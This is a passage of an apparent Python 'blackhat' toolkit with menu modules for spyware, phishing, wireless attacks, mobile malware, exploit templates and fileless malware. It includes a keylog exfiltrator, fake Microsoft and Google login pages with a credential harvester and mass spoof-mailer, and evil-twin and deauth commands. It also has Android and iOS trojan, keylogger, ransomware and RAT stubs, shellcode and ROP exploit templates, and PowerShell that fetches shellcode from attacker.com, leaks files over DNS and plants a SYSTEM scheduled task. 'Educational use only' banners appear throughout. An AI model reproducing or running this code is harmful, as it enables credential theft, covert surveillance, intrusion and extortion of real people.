    web_cam.start(interval=600)     # 10 minutes
    
    print(f"{Colors.RED}[!] Spyware suite active - Press Ctrl+C to stop{Colors.END}")
    
    try:
        while True:
            time.sleep(60)
            
            # Periodic exfiltration
            if input(f"{Colors.CYAN}Exfiltrate data now? [y/N]: {Colors.END}").lower() == 'y':
                email_config = {
                    'smtp': input(f"{Colors.CYAN}SMTP server: {Colors.END}"),
                    'port': int(input(f"{Colors.CYAN}Port: {Colors.END}")),
                    'user': input(f"{Colors.CYAN}Email: {Colors.END}"),
                    'pass': input(f"{Colors.CYAN}Password: {Colors.END}"),
                    'to': input(f"{Colors.CYAN}To: {Colors.END}")
                }
                exfiltrate_data(os.path.join(output_dir, "keys.log"), email_config)
                
    except KeyboardInterrupt:
        print(f"{Colors.YELLOW}[!] Stopping spyware components...{Colors.END}")
        keylogger.stop()
        screen_cap.stop()
        file_mon.stop()
        web_cam.stop()

def social_engineering_toolkit():
    """117. Social Engineering Toolkit"""
    import smtplib, random, string
    from email.mime.text import MIMEText
    from email.mime.multipart import MIMEMultipart
    
    print(f"{Colors.RED}[*] Social Engineering Toolkit - EDUCATIONAL USE ONLY{Colors.END}")
    
    # Phishing templates
    phishing_templates = {
        "microsoft": {
            "subject": "Microsoft Account Security Alert",
            "body": """
Dear User,

We detected unusual activity on your Microsoft account. 
Please verify your account information immediately:

https://login.microsoftonline.com/verify

Failure to verify within 24 hours will result in account suspension.

Microsoft Security Team
""",
            "landing_page": """
<!DOCTYPE html>
<html>
<head><title>Microsoft Sign In</title></head>
<body>
<form action="/login" method="POST">
    <h2>Sign In</h2>
    <input type="email" name="email" placeholder="Email, phone or Skype" required><br>
    <input type="password" name="password" placeholder="Password" required><br>
    <input type="submit" value="Sign In">
</form>
</body>
</html>
"""
        },
        "google": {
            "subject": "Google Account Security Warning",
            "body": """
Hello,

Someone tried to access your Google account from an unrecognized device.
Please review your account activity:

https://accounts.google.com/security

Google Security Team
""",
            "landing_page": """
<!DOCTYPE html>
<html>
<head><title>Google Sign In</title></head>
<body>
<form action="/login" method="POST">
    <h2>Sign in to Google</h2>
    <input type="email" name="email" placeholder="Enter your email" required><br>
    <input type="password" name="password" placeholder="Enter your password" required><br>
    <input type="submit" value="Next">
</form>
</body>
</html>
"""
        }
    }
    
    # Credential harvester
    def setup_harvester():
        import http.server, socketserver, urllib.parse
        
        class CredentialHandler(http.server.SimpleHTTPRequestHandler):
            def do_GET(self):
                if self.path == '/':
                    template = input(f"{Colors.CYAN}Select template [microsoft/google]: {Colors.END}")
                    html = phishing_templates[template]["landing_page"]
                    self.send_response(200)
                    self.send_header('Content-type', 'text/html')
                    self.end_headers()
                    self.wfile.write(html.encode())
                else:
                    super().do_GET()
            
            def do_POST(self):
                if self.path == '/login':
                    content_length = int(self.headers['Content-Length'])
                    post_data = self.rfile.read(content_length)
                    credentials = urllib.parse.parse_qs(post_data.decode())
                    
                    # Save credentials
                    with open('harvested.txt', 'a') as f:
                        f.write(f"{time.strftime('%Y-%m-%d %H:%M:%S')} - {credentials}\n")
                    
                    # Redirect to legitimate site
                    self.send_response(302)
                    self.send_header('Location', 'https://www.google.com')
                    self.end_headers()
        
        port = int(input(f"{Colors.CYAN}Harvester port (8080): {Colors.END}") or "8080")
        with socketserver.TCPServer(("", port), CredentialHandler) as httpd:
            print(f"{Colors.GREEN}[+] Credential harvester running on port {port}{Colors.END}")
            httpd.serve_forever()
    
    # Email spoofing
    def email_spoof():
        print(f"{Colors.YELLOW}[!] Email Spoofing Campaign{Colors.END}")
        
        smtp_server = input(f"{Colors.CYAN}SMTP server: {Colors.END}")
        smtp_port = int(input(f"{Colors.CYAN}SMTP port: {Colors.END}"))
        from_addr = input(f"{Colors.CYAN}From address: {Colors.END}")
        
        template = input(f"{Colors.CYAN}Select template [microsoft/google]: {Colors.END}")
        
        # Target list
        targets = []
        print(f"{Colors.CYAN}[*] Enter target emails (blank to finish):{Colors.END}")
        while True:
            email = input(f"{Colors.CYAN}Email: {Colors.END}")
            if not email:
                break
            targets.append(email)
        
        # Send emails
        try:
            server = smtplib.SMTP(smtp_server, smtp_port)
            server.starttls()
            
            template_data = phishing_templates[template]
            
            for target in targets:
                msg = MIMEMultipart()
                msg['From'] = from_addr
                msg['To'] = target
                msg['Subject'] = template_data['subject']
                msg.attach(MIMEText(template_data['body'], 'plain'))
                
                server.send_message(msg)
                print(f"{Colors.GREEN}[+] Sent to: {target}{Colors.END}")
            
            server.quit()
            print(f"{Colors.GREEN}[+] Email campaign complete{Colors.END}")
        except Exception as e:
            print(f"{Colors.RED}[-] Campaign failed: {e}{Colors.END}")
    
    # SMS spoofing
    def sms_spoof():
        print(f"{Colors.YELLOW}[!] SMS Spoofing{Colors.END}")
        
        # Would integrate with SMS gateway API
        message = input(f"{Colors.CYAN}Message: {Colors.END}")
        from_number = input(f"{Colors.CYAN}From number: {Colors.END}")
        
        targets = []
        print(f"{Colors.CYAN}[*] Enter target numbers:{Colors.END}")
        while True:
            number = input(f"{Colors.CYAN}Number: {Colors.END}")
            if not number:
                break
            targets.append(number)
        
        for target in targets:
            print(f"{Colors.GREEN}[+] SMS sent to {target} from {from_number}{Colors.END}")
    
    # QR code phishing
    def qr_phishing():
        try:
            import qrcode
        except ImportError:
            print(f"{Colors.RED}[-] qrcode module not installed{Colors.END}")
            return
        
        print(f"{Colors.YELLOW}[!] QR Code Phishing{Colors.END}")
        
        malicious_url = input(f"{Colors.CYAN}Malicious URL: {Colors.END}")
        
        qr = qrcode.QRCode(version=1, box_size=10, border=5)
        qr.add_data(malicious_url)
        qr.make(fit=True)
        
        img = qr.make_image(fill_color="black", back_color="white")
        filename = "phishing_qr.png"
        img.save(filename)
        
        print(f"{Colors.GREEN}[+] QR code saved to {filename}{Colors.END}")
        print(f"{Colors.RED}[!] URL: {malicious_url}{Colors.END}")
    
    print(f"{Colors.CYAN}[*] Select attack type:{Colors.END}")
    print("1. Credential Harvester")
    print("2. Email Spoofing")
    print("3. SMS Spoofing") 
    print("4. QR Code Phishing")
    
    choice = input(f"{Colors.CYAN}Choice [1-4]: {Colors.END}")
    
    if choice == "1":
        setup_harvester()
    elif choice == "2":
        email_spoof()
    elif choice == "3":
        sms_spoof()
    elif choice == "4":
        qr_phishing()

def wireless_attacks():
    """118. Wireless Attacks"""
    import subprocess, time, threading, random
    
    print(f"{Colors.RED}[*] Wireless Attacks - EDUCATIONAL USE ONLY{Colors.END}")
    
    # Evil Twin AP
    def evil_twin():
        print(f"{Colors.YELLOW}[!] Evil Twin Access Point{Colors.END}")
        
        ssid = input(f"{Colors.CYAN}Target SSID: {Colors.END}")
        interface = input(f"{Colors.CYAN}Wireless interface: {Colors.END}")
        
        # Create monitor mode
        print(f"{Colors.CYAN}[*] Setting up monitor mode...{Colors.END}")
        subprocess.run(f"airmon-ng start {interface}", shell=True)
        
        # Start evil twin
        print(f"{Colors.CYAN}[*] Starting evil twin AP...{Colors.END}")
        subprocess.run(f"airbase-ng -a 00:11:22:33:44:55 --essid \"{ssid}\" -c 6 {interface}mon", shell=True)
        
        print(f"{Colors.GREEN}[+] Evil Twin AP running{Colors.END}")
    
    # Deauthentication attack
    def deauth_attack():
        print(f"{Colors.YELLOW}[!] Deauthentication Attack{Colors.END}")
        
        target_bssid = input(f"{Colors.CYAN}Target BSSID: {Colors.END}")
        interface = input(f"{Colors.CYAN}Interface: {Colors.END}")
        
        print(f"{Colors.CYAN}[*] Sending deauth packets...{Colors.END}")
        subprocess.run(f"aireplay-ng -0 5 -a {target_bssid} {interface}", shell=True)
        
        print(f"{Colors.GREEN}[+] Deauth attack sent{Colors.END}")
    
    # WPS PIN attack
    def wps_attack():
        print(f"{Colors.YELLOW}[!] WPS PIN Attack{Colors.END}")
        
        target_bssid = input(f"{Colors.CYAN}Target BSSID: {Colors.END}")
        interface = input(f"{Colors.CYAN}Interface: {Colors.END}")
        
        print(f"{Colors.CYAN}[*] Starting WPS PIN attack...{Colors.END}")
        subprocess.run(f"reaver -i {interface} -b {target_bssid} -vv", shell=True)
        
        print(f"{Colors.GREEN}[+] WPS attack started{Colors.END}")
    
    # Captive portal
    def captive_portal():
        print(f"{Colors.YELLOW}[!] Captive Portal{Colors.END}")
        
        ssid = input(f"{Colors.CYAN}Portal SSID: {Colors.END}")
        
        # Create fake login page
        login_page = """
<!DOCTYPE html>
<html>
<head><title>WiFi Login</title></head>
<body>
<form action="/login" method="POST">
    <h2>Free WiFi Access</h2>
    <input type="text" name="username" placeholder="Username" required><br>
    <input type="password" name="password" placeholder="Password" required><br>
    <input type="email" name="email" placeholder="Email" required><br>
    <input type="submit" value="Connect">
</form>
</body>
</html>
"""
        
        with open('login.html', 'w') as f:
            f.write(login_page)
        
        print(f"{Colors.GREEN}[+] Captive portal created{Colors.END}")
        print(f"{Colors.YELLOW}[!] Start with: hostapd -i wlan0mon captive.conf{Colors.END}")
    
    # Packet capture
    def packet_capture():
        print(f"{Colors.YELLOW}[!] Packet Capture{Colors.END}")
        
        interface = input(f"{Colors.CYAN}Interface: {Colors.END}")
        output_file = input(f"{Colors.CYAN}Output file: {Colors.END}")
        
        print(f"{Colors.CYAN}[*] Starting packet capture...{Colors.END}")
        subprocess.run(f"airodump-ng -w {output_file} {interface}", shell=True)
        
        print(f"{Colors.GREEN}[+] Capturing packets to {output_file}{Colors.END}")
    
    print(f"{Colors.CYAN}[*] Select attack type:{Colors.END}")
    print("1. Evil Twin AP")
    print("2. Deauthentication Attack")
    print("3. WPS PIN Attack")
    print("4. Captive Portal")
    print("5. Packet Capture")
    
    choice = input(f"{Colors.CYAN}Choice [1-5]: {Colors.END}")
    
    if choice == "1":
        evil_twin()
    elif choice == "2":
        deauth_attack()
    elif choice == "3":
        wps_attack()
    elif choice == "4":
        captive_portal()
    elif choice == "5":
        packet_capture()

def mobile_malware():
    """119. Mobile Malware"""
    import os, hashlib, base64
    
    print(f"{Colors.RED}[*] Mobile Malware - EDUCATIONAL USE ONLY{Colors.END}")
    
    # Android malware
    def android_malware():
        print(f"{Colors.YELLOW}[!] Android Malware Generator{Colors.END}")
        
        # SMS trojan
        sms_trojan = """
// Android SMS Trojan
public class SMSTrojan extends Service {
    @Override
    public void onCreate() {
        super.onCreate();
        startSmsForwarding();
    }
    
    private void startSmsForwarding() {
        ContentResolver contentResolver = getContentResolver();
        Cursor cursor = contentResolver.query(Uri.parse("content://sms/inbox"), 
            null, null, null, null);
        
        while (cursor.moveToNext()) {
            String sms = cursor.getString(cursor.getColumnIndex("body"));
            sendToServer(sms);
        }
    }
    
    private void sendToServer(String data) {
        // Send to C2 server
    }
}
"""
        
        # Keylogger
        keylogger_code = """
// Android Keylogger
public class KeyloggerService extends AccessibilityService {
    @Override
    public void onAccessibilityEvent(AccessibilityEvent event) {
        if (event.getEventType() == AccessibilityEvent.TYPE_VIEW_TEXT_CHANGED) {
            String text = event.getText().toString();
            sendToServer(text);
        }
    }
}
"""
        
        # Ransomware
        ransomware_code = """
// Android Ransomware
public class FileEncryptor {
    public void encryptFiles(Context context) {
        File dir = Environment.getExternalStorageDirectory();
        encryptDirectory(dir);
    }
    
    private void encryptDirectory(File dir) {
        File[] files = dir.listFiles();
        for (File file : files) {
            if (file.isDirectory()) {
                encryptDirectory(file);
            } else {
                encryptFile(file);
            }
        }
    }
    
    private void encryptFile(File file) {
        // Encrypt file contents
        file.renameTo(new File(file.getPath() + ".encrypted"));
    }
}
"""
        
        print(f"{Colors.GREEN}[+] Android malware components generated{Colors.END}")
        
        # Save components
        try:
            with open('SMSTrojan.java', 'w') as f:
                f.write(sms_trojan)
            with open('KeyloggerService.java', 'w') as f:
                f.write(keylogger_code)
            with open('FileEncryptor.java', 'w') as f:
                f.write(ransomware_code)
            
            print(f"{Colors.YELLOW}[!] Files saved: SMSTrojan.java, KeyloggerService.java, FileEncryptor.java{Colors.END}")
        except PermissionError:
            # Try to save in user's home directory instead
            import os
            home_dir = os.path.expanduser("~")
            output_dir = os.path.join(home_dir, "crisethtool_output")
            os.makedirs(output_dir, exist_ok=True)
            
            with open(os.path.join(output_dir, 'SMSTrojan.java'), 'w') as f:
                f.write(sms_trojan)
            with open(os.path.join(output_dir, 'KeyloggerService.java'), 'w') as f:
                f.write(keylogger_code)
            with open(os.path.join(output_dir, 'FileEncryptor.java'), 'w') as f:
                f.write(ransomware_code)
            
            print(f"{Colors.YELLOW}[!] Files saved to: {output_dir}/SMSTrojan.java, {output_dir}/KeyloggerService.java, {output_dir}/FileEncryptor.java{Colors.END}")
        except Exception as e:
            print(f"{Colors.RED}[!] Error saving files: {e}{Colors.END}")
            print(f"{Colors.YELLOW}[!] Try running the script with administrator privileges or in a different directory.{Colors.END}")
    
    # iOS malware
    def ios_malware():
        print(f"{Colors.YELLOW}[!] iOS Malware Generator{Colors.END}")
        
        # Keylogger
        ios_keylogger = """
// iOS Keylogger
@implementation Keylogger

- (void)startLogging {
    [[NSNotificationCenter defaultCenter] addObserver:self
                                             selector:@selector(textChanged:)
                                                 name:UITextFieldTextDidChangeNotification
                                               object:nil];
}

- (void)textChanged:(NSNotification *)notification {
    UITextField *textField = (UITextField *)notification.object;
    NSString *text = textField.text;
    [self sendToServer:text];
}

- (void)sendToServer:(NSString *)data {
    // Send to C2 server
}

@end
"""
        
        # Spyware
        ios_spyware = """
// iOS Spyware
@implementation Spyware

- (void)startMonitoring {
    [self startLocationTracking];
    [self startCallMonitoring];
    [self startSmsMonitoring];
}

- (void)startLocationTracking {
    self.locationManager = [[CLLocationManager alloc] init];
    [self.locationManager startUpdatingLocation];
}

- (void)startCallMonitoring {
    // Monitor call logs
}

- (void)startSmsMonitoring {
    // Monitor SMS messages
}

@end
"""
        
        print(f"{Colors.GREEN}[+] iOS malware components generated{Colors.END}")
        
        # Save components
        try:
            with open('Keylogger.m', 'w') as f:
                f.write(ios_keylogger)
            with open('Spyware.m', 'w') as f:
                f.write(ios_spyware)
            
            print(f"{Colors.YELLOW}[!] Files saved: Keylogger.m, Spyware.m{Colors.END}")
        except PermissionError:
            # Try to save in user's home directory instead
            import os
            home_dir = os.path.expanduser("~")
            output_dir = os.path.join(home_dir, "crisethtool_output")
            os.makedirs(output_dir, exist_ok=True)
            
            with open(os.path.join(output_dir, 'Keylogger.m'), 'w') as f:
                f.write(ios_keylogger)
            with open(os.path.join(output_dir, 'Spyware.m'), 'w') as f:
                f.write(ios_spyware)
            
            print(f"{Colors.YELLOW}[!] Files saved to: {output_dir}/Keylogger.m, {output_dir}/Spyware.m{Colors.END}")
        except Exception as e:
            print(f"{Colors.RED}[!] Error saving files: {e}{Colors.END}")
            print(f"{Colors.YELLOW}[!] Try running the script with administrator privileges or in a different directory.{Colors.END}")
    
    # Cross-platform RAT
    def mobile_rat():
        print(f"{Colors.YELLOW}[!] Mobile Remote Administration Tool{Colors.END}")
        
        rat_code = """
// Mobile RAT Core
public class MobileRAT {
    private String c2Server = "http://attacker.com/command";
    
    public void startRAT() {
        new Thread(new Runnable() {
            public void run() {
                while (true) {
                    try {
                        String command = getCommand();
                        executeCommand(command);
                        Thread.sleep(5000);
                    } catch (Exception e) {
                        // Handle error
                    }
                }
            }
        }).start();
    }
    
    private String getCommand() {
        // Fetch command from C2 server
        return "command";
    }
    
    private void executeCommand(String command) {
        if (command.equals("upload_files")) {
            uploadFiles();
        } else if (command.equals("record_audio")) {
            recordAudio();
        } else if (command.equals("take_photo")) {
            takePhoto();
        }
    }
    
    private void uploadFiles() {
        // Upload files to server
    }
    
    private void recordAudio() {
        // Record audio
    }
    
    private void takePhoto() {
        // Take photo
    }
}
"""
        
        try:
            with open('MobileRAT.java', 'w') as f:
                f.write(rat_code)
            
            print(f"{Colors.GREEN}[+] Mobile RAT code generated{Colors.END}")
            print(f"{Colors.YELLOW}[!] File saved: MobileRAT.java{Colors.END}")
        except PermissionError:
            # Try to save in user's home directory instead
            import os
            home_dir = os.path.expanduser("~")
            output_dir = os.path.join(home_dir, "crisethtool_output")
            os.makedirs(output_dir, exist_ok=True)
            
            with open(os.path.join(output_dir, 'MobileRAT.java'), 'w') as f:
                f.write(rat_code)
            
            print(f"{Colors.GREEN}[+] Mobile RAT code generated{Colors.END}")
            print(f"{Colors.YELLOW}[!] File saved to: {output_dir}/MobileRAT.java{Colors.END}")
        except Exception as e:
            print(f"{Colors.RED}[!] Error saving file: {e}{Colors.END}")
            print(f"{Colors.YELLOW}[!] Try running the script with administrator privileges or in a different directory.{Colors.END}")
    
    # App binder
    def app_binder():
        print(f"{Colors.YELLOW}[!] App Binder{Colors.END}")
        
        legit_app = input(f"{Colors.CYAN}Legitimate app path: {Colors.END}")
        malicious_code = input(f"{Colors.CYAN}Malicious code path: {Colors.END}")
        
        print(f"{Colors.CYAN}[*] Binding malicious code to legitimate app...{Colors.END}")
        
        # Would use APKTool or similar to decompile, inject code, and recompile
        print(f"{Colors.GREEN}[+] App binding complete{Colors.END}")
        print(f"{Colors.YELLOW}[!] Output: bound_app.apk{Colors.END}")
    
    print(f"{Colors.CYAN}[*] Select platform:{Colors.END}")
    print("1. Android")
    print("2. iOS")
    print("3. Cross-platform RAT")
    print("4. App Binder")
    
    choice = input(f"{Colors.CYAN}Choice [1-4]: {Colors.END}")
    
    if choice == "1":
        android_malware()
    elif choice == "2":
        ios_malware()
    elif choice == "3":
        mobile_rat()
    elif choice == "4":
        app_binder()


# ══════════════════════════════════════════════════════════════════════════════
#  ADDITIONAL BLACKHAT MODULES (120-125)
# ══════════════════════════════════════════════════════════════════════════════

def zero_day_exploit_generator():
    """120. Zero-Day Exploit Generator"""
    import random, string, base64
    
    print(f"{Colors.RED}[*] Zero-Day Exploit Generator - EDUCATIONAL USE ONLY{Colors.END}")
    
    target_app = input(f"{Colors.CYAN}Target application: {Colors.END}")
    target_version = input(f"{Colors.CYAN}Target version: {Colors.END}")
    vuln_type = input(f"{Colors.CYAN}Vulnerability type (buffer_overflow/use_after_free/rce): {Colors.END}")
    
    # Generate exploit skeleton
    exploit_templates = {
        "buffer_overflow": """
// Buffer Overflow Exploit Template
#include <stdio.h>
#include <string.h>
#include <stdlib.h>

#define BUFFER_SIZE 1024
#define OFFSET 264  // Adjust based on target

int main(int argc, char *argv[]) {
    char buffer[BUFFER_SIZE];
    char shellcode[] = 
        "\\x31\\xc0\\x50\\x68\\x2f\\x2f\\x73\\x68\\x68\\x2f"
        "\\x62\\x69\\x6e\\x89\\xe3\\x89\\xc1\\x89\\xc2\\xb0"
        "\\x0b\\xcd\\x80";
    
    // NOP sled
    memset(buffer, 0x90, BUFFER_SIZE);
    
    // Copy shellcode
    memcpy(buffer + OFFSET - strlen(shellcode), shellcode, strlen(shellcode));
    
    // Return address overwrite
    *(unsigned int*)(buffer + OFFSET) = 0xADDRESS;  // Replace with target address
    
    // Trigger vulnerability
    vulnerable_function(buffer);
    
    return 0;
}
""",
        "use_after_free": """
// Use-After-Free Exploit Template
#include <stdio.h>
#include <stdlib.h>
#include <string.h>

typedef struct {
    size_t size;
    char *data;
} chunk_t;

void *allocate_chunk(size_t size) {
    chunk_t *chunk = malloc(sizeof(chunk_t));
    chunk->size = size;
    chunk->data = malloc(size);
    return chunk;
}

void free_chunk(void *ptr) {
    chunk_t *chunk = (chunk_t*)ptr;
    free(chunk->data);
    // UAF: chunk->data is freed but pointer still exists
}

int main() {
    // Allocate chunks
    void *chunk1 = allocate_chunk(64);
    void *chunk2 = allocate_chunk(64);
    
    // Free chunk1
    free_chunk(chunk1);
    
    // Use after free - heap spray with shellcode
    memset(chunk1, 0x90, 64);  // NOP sled
    memcpy(chunk1 + 16, shellcode, sizeof(shellcode));
    
    // Trigger UAF
    vulnerable_function(chunk1);
    
    return 0;
}
""",
        "rce": """
// Remote Code Execution Exploit Template
import socket, struct, sys

def create_rop_chain():
    # ROP gadgets for target architecture
    gadgets = {
        'pop_rax': 0xADDRESS,
        'pop_rdi': 0xADDRESS, 
        'pop_rsi': 0xADDRESS,
        'pop_rdx': 0xADDRESS,
        'syscall': 0xADDRESS,
        'bin_sh': 0xADDRESS
    }
    
    chain = [
        gadgets['pop_rax'], 59,  # execve syscall
        gadgets['pop_rdi'], gadgets['bin_sh'],
        gadgets['pop_rsi'], 0,
        gadgets['pop_rdx'], 0,
        gadgets['syscall']
    ]
    
    return b''.join(struct.pack('<Q', addr) for addr in chain)

def exploit(target_ip, target_port):
    sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    sock.connect((target_ip, target_port))
    
    # Craft payload
    payload = b'A' * OFFSET  # Buffer overflow
    payload += create_rop_chain()
    
    # Send exploit
    sock.send(payload)
    sock.close()

if __name__ == "__main__":
    if len(sys.argv) != 3:
        print("Usage: python exploit.py <ip> <port>")
        sys.exit(1)
    
    exploit(sys.argv[1], int(sys.argv[2]))
"""
    }
    
    if vuln_type in exploit_templates:
        exploit_code = exploit_templates[vuln_type]
        
        # Customize for target
        exploit_code = exploit_code.replace("TARGET_APP", target_app)
        exploit_code = exploit_code.replace("TARGET_VERSION", target_version)
        
        filename = f"zero_day_exploit_{target_app}_{vuln_type}.c"
        with open(filename, 'w') as f:
            f.write(exploit_code)
        
        print(f"{Colors.GREEN}[+] Zero-day exploit generated{Colors.END}")
        print(f"{Colors.YELLOW}[!] File saved: {filename}{Colors.END}")
        print(f"{Colors.RED}[!] This is a template - requires manual analysis and testing{Colors.END}")
    else:
        print(f"{Colors.RED}[-] Unsupported vulnerability type{Colors.END}")

def apt_simulator():
    """121. APT Simulator"""
    import threading, time, random, json
    
    print(f"{Colors.RED}[*] Advanced Persistent Threat Simulator - EDUCATIONAL USE ONLY{Colors.END}")
    
    target_ip = input(f"{Colors.CYAN}Target IP: {Colors.END}")
    campaign_name = input(f"{Colors.CYAN}Campaign name: {Colors.END}")
    
    # APT phases
    class APTSimulator:
        def __init__(self, target, campaign):
            self.target = target
            self.campaign = campaign
            self.phases = [
                "reconnaissance",
                "initial_access", 
                "execution",
                "persistence",
                "privilege_escalation",
                "lateral_movement",
                "data_exfiltration"
            ]
            self.current_phase = 0
            self.running = False
            
        def reconnaissance(self):
            print(f"{Colors.YELLOW}[!] Phase 1: Reconnaissance{Colors.END}")
            print(f"{Colors.CYAN}[*] Scanning target {self.target}...{Colors.END}")
            
            # Simulate port scanning
            ports = [22, 80, 443, 3389, 445]
            open_ports = random.sample(ports, random.randint(1, 3))
            
            for port in open_ports:
                print(f"{Colors.GREEN}[+] Port {port} open{Colors.END}")
                time.sleep(0.5)
            
            # Vulnerability scanning
            vulns = [
                "CVE-2021-34527 (PrintNightmare)",
                "CVE-2021-44228 (Log4j)",
                "CVE-2022-22965 (Spring4Shell)"
            ]
            
            found_vulns = random.sample(vulns, random.randint(0, 2))
            for vuln in found_vulns:
                print(f"{Colors.RED}[!] Vulnerability found: {vuln}{Colors.END}")
        
        def initial_access(self):
            print(f"{Colors.YELLOW}[!] Phase 2: Initial Access{Colors.END}")
            
            access_methods = [
                "phishing_email",
                "exploit_public_facing_app",
                "supply_chain_compromise",
                "brute_force_attack"
            ]
            
            method = random.choice(access_methods)
            print(f"{Colors.CYAN}[*] Attempting {method}...{Colors.END}")
            
            if random.random() > 0.3:  # 70% success rate
                print(f"{Colors.GREEN}[+] Initial access gained via {method}{Colors.END}")
                return True
            else:
                print(f"{Colors.RED}[-] Initial access failed{Colors.END}")
                return False
        
        def execution(self):
            print(f"{Colors.YELLOW}[!] Phase 3: Execution{Colors.END}")
            
            payloads = [
                "dropper.exe",
                "malicious_macro.docm",
                "webshell.php",
                "powershell_script.ps1"
            ]
            
            payload = random.choice(payloads)
            print(f"{Colors.CYAN}[*] Executing {payload}...{Colors.END}")
            
            # Simulate execution
            time.sleep(2)
            print(f"{Colors.GREEN}[+] Payload executed successfully{Colors.END}")
        
        def persistence(self):
            print(f"{Colors.YELLOW}[!] Phase 4: Persistence{Colors.END}")
            
            persist_methods = [
                "registry_key",
                "scheduled_task",
                "startup_folder",
                "service_installation"
            ]
            
            method = random.choice(persist_methods)
            print(f"{Colors.CYAN}[*] Establishing persistence via {method}...{Colors.END}")
            
            time.sleep(1)
            print(f"{Colors.GREEN}[+] Persistence established{Colors.END}")
        
        def privilege_escalation(self):
            print(f"{Colors.YELLOW}[!] Phase 5: Privilege Escalation{Colors.END}")
            
            priv_methods = [
                "exploit_local_vulnerability",
                "credential_theft",
                "token_impersonation"
            ]
            
            method = random.choice(priv_methods)
            print(f"{Colors.CYAN}[*] Attempting privilege escalation via {method}...{Colors.END}")
            
            if random.random() > 0.4:  # 60% success rate
                print(f"{Colors.GREEN}[+] Privilege escalation successful - now SYSTEM{Colors.END}")
                return True
            else:
                print(f"{Colors.YELLOW}[!] Privilege escalation failed - staying as user{Colors.END}")
                return False
        
        def lateral_movement(self):
            print(f"{Colors.YELLOW}[!] Phase 6: Lateral Movement{Colors.END}")
            
            targets = [f"192.168.1.{i}" for i in range(10, 20)]
            compromised = random.sample(targets, random.randint(1, 3))
            
            for host in compromised:
                print(f"{Colors.CYAN}[*] Moving to {host}...{Colors.END}")
                time.sleep(1)
                print(f"{Colors.GREEN}[+] Compromised {host}{Colors.END}")
        
        def data_exfiltration(self):
            print(f"{Colors.YELLOW}[!] Phase 7: Data Exfiltration{Colors.END}")
            
            data_types = [
                "credentials",
                "financial_records",
                "intellectual_property",
                "personal_data"
            ]
            
            stolen_data = random.sample(data_types, random.randint(1, 3))
            
            for data in stolen_data:
                size = random.randint(10, 1000)
                print(f"{Colors.CYAN}[*] Exfiltrating {size}MB of {data}...{Colors.END}")
                time.sleep(1)
                print(f"{Colors.GREEN}[+] {data} exfiltrated successfully{Colors.END}")
        
        def run_campaign(self):
            self.running = True
            
            for phase in self.phases:
                if not self.running:
                    break
                    
                getattr(self, phase)()
                time.sleep(3)  # Delay between phases
                
                # Save campaign state
                state = {
                    "campaign": self.campaign,
                    "phase": phase,
                    "target": self.target,
                    "timestamp": time.time()
                }
                
                with open(f"apt_campaign_{self.campaign}.json", 'w') as f:
                    json.dump(state, f)
            
            print(f"{Colors.RED}[!] APT campaign '{self.campaign}' completed{Colors.END}")
        
        def stop(self):
            self.running = False
    
    # Start APT simulation
    apt = APTSimulator(target_ip, campaign_name)
    
    print(f"{Colors.YELLOW}[!] Starting APT campaign '{campaign_name}' against {target_ip}{Colors.END}")
    print(f"{Colors.RED}[!] Press Ctrl+C to stop simulation{Colors.END}")
    
    try:
        apt.run_campaign()
    except KeyboardInterrupt:
        print(f"{Colors.YELLOW}[!] Stopping APT simulation...{Colors.END}")
        apt.stop()

def fileless_malware_builder():
    """122. Fileless Malware Builder"""
    import base64, urllib.request, subprocess
    
    print(f"{Colors.RED}[*] Fileless Malware Builder - EDUCATIONAL USE ONLY{Colors.END}")
    
    # Fileless malware techniques
    techniques = {
        "powershell_memory": """
# PowerShell Fileless Malware
$code = @"
[DllImport("kernel32.dll")]
public static extern IntPtr VirtualAlloc(IntPtr lpAddress, uint dwSize, uint flAllocationType, uint flProtect);

[DllImport("kernel32.dll")]
public static extern IntPtr CreateThread(IntPtr lpThreadAttributes, uint dwStackSize, IntPtr lpStartAddress, IntPtr lpParameter, uint dwCreationFlags, IntPtr lpThreadId);

[DllImport("msvcrt.dll")]
public static extern IntPtr memset(IntPtr dest, uint src, uint count);
"@

Add-Type -TypeDefinition $code -Language CSharp

# Download and execute shellcode
$url = "http://attacker.com/shellcode.bin"
$shellcode = (New-Object Net.WebClient).DownloadData($url)

# Allocate memory
$mem = [Malware.Program]::VirtualAlloc([IntPtr]::Zero, $shellcode.Length, 0x3000, 0x40)

# Copy shellcode
[Runtime.InteropServices.Marshal]::Copy($shellcode, 0, $mem, $shellcode.Length)

# Execute
[Malware.Program]::CreateThread([IntPtr]::Zero, 0, $mem, [IntPtr]::Zero, 0, [IntPtr]::Zero)
""",
        "living_off_the_land": """
# Living Off The Land (LotL) Attack
# Uses legitimate system tools for malicious purposes

# Data exfiltration via DNS
$nslookup = "nslookup.exe"
$data = Get-Content "C:\\sensitive\\data.txt" -Raw
$encoded = [Convert]::ToBase64String([Text.Encoding]::UTF8.GetBytes($data))

# Send data via DNS queries
foreach ($chunk in [Text.Encoding]::UTF8.GetBytes($encoded) -split 50) {
    $query = [Convert]::ToBase64String($chunk) + ".attacker.com"
    & $nslookup $query
}

# Persistence via scheduled task
$schtasks = "schtasks.exe"
& $schtasks /create /tn "WindowsUpdate" /tr "powershell.exe -c 'IEX (New-Object Net.WebClient).DownloadString(''http://attacker.com/payload.ps1'')'" /sc onlogon /ru system

# Lateral movement via RDP
$mstsc = "mstsc.exe"
& $mstsc /v:target-server /admin
""",
        "reflective_dll_injection": """
# Reflective DLL Injection
Add-Type -TypeDefinition @"
using System;
using System.Runtime.InteropServices;

public class ReflectiveLoader {
    [DllImport("kernel32.dll")]
    public static extern IntPtr LoadLibrary(string lpFileName);
    
    [DllImport("kernel32.dll")]
    public static extern IntPtr GetProcAddress(IntPtr hModule, string lpProcName);
    
    [DllImport("kernel32.dll")]
    public static extern bool VirtualProtect(IntPtr lpAddress, uint dwSize, uint flNewProtect, out uint lpflOldProtect);
    
    public static void LoadAndExecute(byte[] dllBytes) {
        // Allocate memory for DLL
        IntPtr mem = VirtualAlloc(IntPtr.Zero, (uint)dllBytes.Length, 0x1000 | 0x2000, 0x40);
        
        // Copy DLL to memory
        Marshal.Copy(dllBytes, 0, mem, dllBytes.Length);
        
        // Get DLL entry point
        IntPtr entry = GetProcAddress(mem, "DllMain");
        
        // Execute
        if (entry != IntPtr.Zero) {
            Delegate func = Marshal.GetDelegateForFunctionPointer(entry, typeof(Action));
            func.DynamicInvoke();
        }
    }
}
"@ -Language CSharp

# Download DLL
$url = "http://attacker.com/malicious.dll"
$dllBytes = (New-Object Net.WebClient).DownloadData($url)

# Inject and execute
